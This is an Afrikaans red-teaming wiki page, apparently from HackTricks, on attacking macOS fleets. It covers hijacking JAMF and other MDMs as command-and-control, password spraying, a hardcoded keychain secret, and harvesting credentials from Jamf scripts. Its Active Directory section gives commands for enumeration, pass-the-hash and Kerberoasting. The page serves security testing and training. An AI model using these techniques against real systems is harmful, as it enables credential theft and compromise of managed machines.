# <span class="translation-source-anchor" id="macos-red-teaming"></span>macOS-roo spanwerk

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Misbruik van MDM’s

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

As jy daarin slaag om **administrateur-aanmeldbesonderhede te kompromitteer** om toegang tot die bestuursplatform te kry, kan jy **moontlik al die rekenaars kompromitteer** deur jou wanware op die masjiene te versprei.

Vir rooispanwerk in macOS-omgewings word dit sterk aanbeveel om ’n mate van begrip te hê van hoe MDM’s werk:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Gebruik van MDM as ’n C2

’n MDM sal toestemming hê om profiele te installeer, te raadpleeg of te verwyder, toepassings te installeer, plaaslike administrateurrekeninge te skep, ’n firmwarewagwoord in te stel, die FileVault-sleutel te verander...

Om jou eie MDM te laat loop, moet jy **jou CSR deur ’n verskaffer laat onderteken**, wat jy kan probeer verkry met [**https://mdmcert.download/**](https://mdmcert.download/). En om jou eie MDM vir Apple-toestelle te laat loop, kan jy [**MicroMDM**](https://github.com/micromdm/micromdm) gebruik.

MDM-inskrywing maak **nie** outomaties die bestuurbediener se TLS-sertifikaat ’n vertroude CA nie, en verleen ook nie ’n toepassing-ondertekeningsidentiteit nie. As die bediener ’n private CA gebruik, moet sy wortel- en intermediêre sertifikate in die inskrywingsprofiel of ’n afsonderlike vertrouensprofiel voorsien word. Die kliëntidentiteitsertifikaat wat vir MDM-verifikasie gebruik word, is ’n ander sertifikaat.<sup>[[7]](#references)</sup>

’n Afgelaaide MDM-inskrywingsprofiel (`.mobileconfig`) moet in **Stelselinstellings → Algemeen → Toestelbestuur** oopgemaak en goedgekeur word. As jy dit bloot in ’n `.pkg` plaas wat as wortel geïnstalleer is, of in ’n ZIP-lêer wat met Safari oopgemaak is, sal ’n huidige Mac nie stilweg ingeskryf word nie. Sien [gedrag van konfigurasieprofiele](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Outomatiese toestelinskrywing tydens Opstellingsassistent is ’n afsonderlike proses. Sien [bedrieglike inskrywing van ’n ander organisasie se toestel](macos-mdm/enrolling-devices-in-other-organisations.md) vir die ander voorvereistes daarvan.<sup>[[9]](#references)</sup>

Die **Mythic-agent Orthrus** gebruik hierdie tegniek.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Ontplooiing van ’n pakket deur ’n beheerde MDM

Op ’n **toesiggehoude Mac met macOS 26 of later** laat beheer oor die MDM-diens ’n `com.apple.configuration.package`-verklaring in die stelselomvang toe.<sup>[[10]](#references)</sup> Die pakket moet ’n handtekening hê wat die toestel kan verifieer, maar die toepassing daarvan het nie ’n afsonderlike Developer ID-handtekening nodig nie: Gatekeeper kontroleer nie toepassings wat deur toestelbestuur geïnstalleer is nie.<sup>[[11]](#references)</sup> ’n Vertroude TLS-sertifikaat vir die bediener gee op sigself nie aan die operateur die private sleutel of ondertekeningsregte wat vir daardie pakkethandtekening nodig is nie.<sup>[[11]](#references)[[12]](#references)</sup>

Bou ’n ondertekende toetspakket, bereken die digest daarvan en publiseer die pakket en ’n `ManifestURL`-plist oor HTTPS. Die manifes benodig een `software-package`-bate met sy URL en SHA-256, plus ’n unieke `bundle-identifier` en `bundle-version`.<sup>[[11]](#references)</sup> Stuur dan ’n pakketverklaring met daardie manifes-URL en stel `InstallBehavior.Install` op `Required`; kontroleer die `package.list`-statusitem vir die installering of foute.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

’n Minimale verklaring van vereiste installasies, ingedien deur die MDM-diens, lyk so (vervang die URL en albei UUID’s).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Misbruik van JAMF PRO

JAMF kan **pasgemaakte skrifte** (skrifte wat deur die stelseladministrateur ontwikkel is), **inheemse loonvragte** (plaaslike rekening skep, EFI-wagwoord instel, lêer-/prosesmonitering...) en **MDM** (toestelkonfigurasies, toestelsertifikate...) uitvoer.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>JAMF-selfregistrasie

Gaan na ’n bladsy soos `https://<company-name>.jamfcloud.com/enroll/` om te sien of hulle **selfregistrasie geaktiveer** het. As dit wel geaktiveer is, kan dit **aanmeldbewyse vra om toegang te verkry**.

Jy kan die skrif [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) gebruik om ’n wagwoordbespuitingsaanval uit te voer.

Verder kan jy, nadat jy geldige aanmeldbesonderhede gevind het, dalk ander gebruikersname met die volgende vorm brute-force:

![Misbruik van JAMF PRO - JAMF-selfregistrasie: Verder kan jy, nadat jy geldige aanmeldbesonderhede gevind het, dalk ander gebruikersname met die volgende vorm brute-force](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>JAMF-toestelverifikasie

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Die **`jamf`** -binêre lêer het die geheim bevat om die sleutelhouer oop te maak, wat ten tyde van die ontdekking **gedeel** is deur almal, en dit was: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Verder **bly** jamf **as ’n LaunchDaemon** voortbestaan in **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Oorname van JAMF-toestelle

Die **JSS** -**URL** (Jamf Software Server) wat **`jamf`** sal gebruik, is geleë in **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Hierdie lêer bevat basies die URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

’n Aanvaller kan dus ’n kwaadwillige pakket (`pkg`) neerlê wat **hierdie lêer oorskryf** wanneer dit geïnstalleer word, en die **URL instel op ’n Mythic C2-luisteraar van ’n Typhon-agent** , sodat JAMF nou as C2 misbruik kan word.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>JAMF-nabootsing

Om die **kommunikasie tussen ’n toestel en JMF na te boots** , benodig jy:

- Die toestel se **UUID** : `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- Die **JAMF-sleutelhouer** vanaf: `/Library/Application\ Support/Jamf/JAMF.keychain`, wat die toestelsertifikaat bevat

Met hierdie inligting, **skep ’n VM** met die **gesteelde** hardeware-**UUID** en met **SIP gedeaktiveer**, plaas die **JAMF-sleutelhouer** neer, **haak in** op die Jamf-**agent** en steel sy inligting.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Diefstal van geheime

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Jy kan ook die ligging `/Library/Application Support/Jamf/tmp/` monitor vir die **pasgemaakte skrifte** wat administrateurs moontlik via Jamf wil uitvoer, aangesien hulle **hier geplaas, uitgevoer en verwyder** word. Hierdie skrifte **kan aanmeldbewyse bevat**.

Dit is egter moontlik dat **aanmeldbewyse** as **parameters** aan hierdie skrifte deurgegee word, dus sal jy `ps aux | grep -i jamf` moet monitor (selfs sonder om root te wees).

Die skrif [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) kan luister vir nuwe lêers wat bygevoeg word en nuwe prosesargumente.

### <span class="translation-source-anchor" id="macos-remote-access"></span>macOS-afstandtoegang

En ook oor **MacOS** se “spesiale” **netwerk** **protokolle**:


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

In sommige gevalle sal jy vind dat die **MacOS-rekenaar aan ’n AD gekoppel is**. In hierdie scenario moet jy probeer om die Active Directory te **inventariseer** , soos jy gewoond is. Vind ’n bietjie **hulp** op die volgende bladsye:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Sommige **plaaslike MacOS-nutsgoed** wat jou ook kan help, is `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Daar is ook nutsgoed wat vir MacOS voorberei is om die AD outomaties te inventariseer en met Kerberos te werk:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound is ’n uitbreiding vir die Bloodhound-ouditnutsding wat dit moontlik maak om Active Directory-verhoudings op MacOS-gashere te versamel en in te voer.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost is ’n Objective-C-projek wat ontwerp is om met die Heimdal krb5-API’s op macOS te kommunikeer. Die doel van die projek is om beter sekuriteitstoetsing rondom Kerberos op macOS-toestelle moontlik te maak deur inheemse API’s te gebruik, sonder dat enige ander raamwerk of pakkette op die teiken nodig is.
- [**Orchard**](https://github.com/its-a-feature/Orchard): ’n JavaScript for Automation (JXA)-nutsding vir die inventarisering van Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Domeininligting

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Gebruikers

Die drie tipes MacOS-gebruikers is:

- **Plaaslike gebruikers** — Word deur die plaaslike OpenDirectory-diens bestuur en is op geen manier aan die Active Directory gekoppel nie.
- **Netwerkgebruikers** — Vlugtige Active Directory-gebruikers wat ’n verbinding met die DC-bediener nodig het om te staaf.
- **Mobiele gebruikers** — Active Directory-gebruikers met ’n plaaslike rugsteun van hul bewyse en lêers.

Die plaaslike inligting oor gebruikers en groepe word in die vouer _/var/db/dslocal/nodes/Default._ gestoor.\
Byvoorbeeld, die inligting oor ’n gebruiker met die naam _mark_ word in _/var/db/dslocal/nodes/Default/users/mark.plist_ gestoor, en die inligting oor die groep _admin_ is in _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Benewens die gebruik van die HasSession- en AdminTo-randverbindings, voeg **MacHound drie nuwe randverbindings** by die Bloodhound-databasis:<sup>[[2]](#references)</sup>

- **CanSSH** - entiteit wat toegelaat word om via SSH aan die gasheer te koppel
- **CanVNC** - entiteit wat toegelaat word om via VNC aan die gasheer te koppel
- **CanAE** - entiteit wat toegelaat word om AppleEvent-skrifte op die gasheer uit te voer

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Meer inligting in [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Computer$-wagwoord

Kry wagwoorde met:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Dit is moontlik om toegang tot die **`Computer$`** -wagwoord in die Stelsel-sleutelhouer te kry.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Oor-die-Hash-aanval

Kry ’n TGT vir ’n spesifieke gebruiker en diens:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Sodra die TGT verkry is, is dit moontlik om dit met die volgende in die huidige sessie in te spuit:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Met die verkrygde dienstickets is dit moontlik om toegang tot delings op ander rekenaars te probeer kry:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Toegang tot die sleutelhouer

Die sleutelhouer bevat waarskynlik sensitiewe inligting wat, indien dit verkry word sonder om ’n versoek te veroorsaak, kan help om ’n rooi-span-oefening voort te sit:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Eksterne dienste

MacOS-rooispanwerk verskil van gewone Windows-rooispanwerk, aangesien **MacOS gewoonlik direk met verskeie eksterne platforms geïntegreer is**. ’n Algemene MacOS-opstelling bied toegang tot die rekenaar met **OneLogin-gesinkroniseerde aanmeldbewyse, en toegang tot verskeie eksterne dienste** (soos github, aws...) via OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Diverse rooispan-tegnieke

### Safari

Wanneer ’n lêer in Safari afgelaai word, sal dit **outomaties oopgemaak** word as dit ’n "veilige" lêer is. As jy byvoorbeeld **’n zip-lêer aflaai**, sal dit outomaties uitgepak word:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Gone Apple Pickin': Rooi spanwerk in MacOS-omgewings in 2021 - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Bekendstelling van MacHound: ’n oplossing vir aanvalle op macOS Active Directory](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - Domein-opsommingsopdragte (ekwivalente van dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Kom na die donker kant, ons het appels: Maak macOS-bestuur boos](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: "’n Aanvaller se perspektief op Jamf-konfigurasies" - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Active Directory-ontdekking met ’n Mac - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Bestuur van sertifikate vir toestelbestuurdienste en toestelle](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Gebruik konfigurasieprofiele op Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Ontplooiing van toestelbestuur-inskrywingsprofiele](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Pakketverklaring](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Installeer pakkette](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Identiteite](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
